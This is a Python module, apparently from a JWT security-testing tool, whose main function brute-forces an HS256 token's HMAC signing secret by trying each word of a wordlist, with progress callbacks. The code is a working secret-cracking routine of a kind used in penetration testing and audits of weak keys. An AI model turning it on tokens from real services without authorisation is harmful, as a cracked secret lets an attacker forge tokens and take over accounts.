import hashlib
import hmac
from pathlib import Path
from typing import Callable

from .utils import b64url_decode


def _verify(signing_input: bytes, expected_sig: bytes, secret: str) -> bool:
    actual = hmac.new(secret.encode(), signing_input, hashlib.sha256).digest()
    return hmac.compare_digest(actual, expected_sig)


def bruteforce_hs256(
    token: str,
    wordlist_path: str,
    callback: Callable[[int, str | None], None] | None = None,
) -> str | None:
    """
    Brute-force an HS256 JWT HMAC secret against a wordlist.

    Args:
        token:         The HS256 JWT to crack.
        wordlist_path: Path to a newline-delimited wordlist (e.g. rockyou.txt).
        callback:      Optional function called as callback(n_tried, found_secret).
                       found_secret is None on progress updates, str when cracked.

    Returns:
        The cracked secret string, or None if exhausted.
    """
    parts = token.strip().split('.')
    if len(parts) != 3:
        raise ValueError("Token must have exactly 3 parts (header.payload.signature)")

    signing_input = f"{parts[0]}.{parts[1]}".encode()
    try:
        expected_sig = b64url_decode(parts[2])
    except Exception as exc:
        raise ValueError(f"Cannot decode signature: {exc}") from exc

    if not Path(wordlist_path).exists():
        raise FileNotFoundError(f"Wordlist not found: {wordlist_path}")

    tried = 0
    with open(wordlist_path, encoding='utf-8', errors='ignore') as fh:
        for line in fh:
            word = line.rstrip('\r\n')
            tried += 1
            if _verify(signing_input, expected_sig, word):
                if callback:
                    callback(tried, word)
                return word
            if callback and tried % 10_000 == 0:
                callback(tried, None)

    return None


def count_lines(path: str) -> int:
    """Fast line count for progress bar sizing."""
    n = 0
    with open(path, 'rb') as fh:
        for _ in fh:
            n += 1
    return n
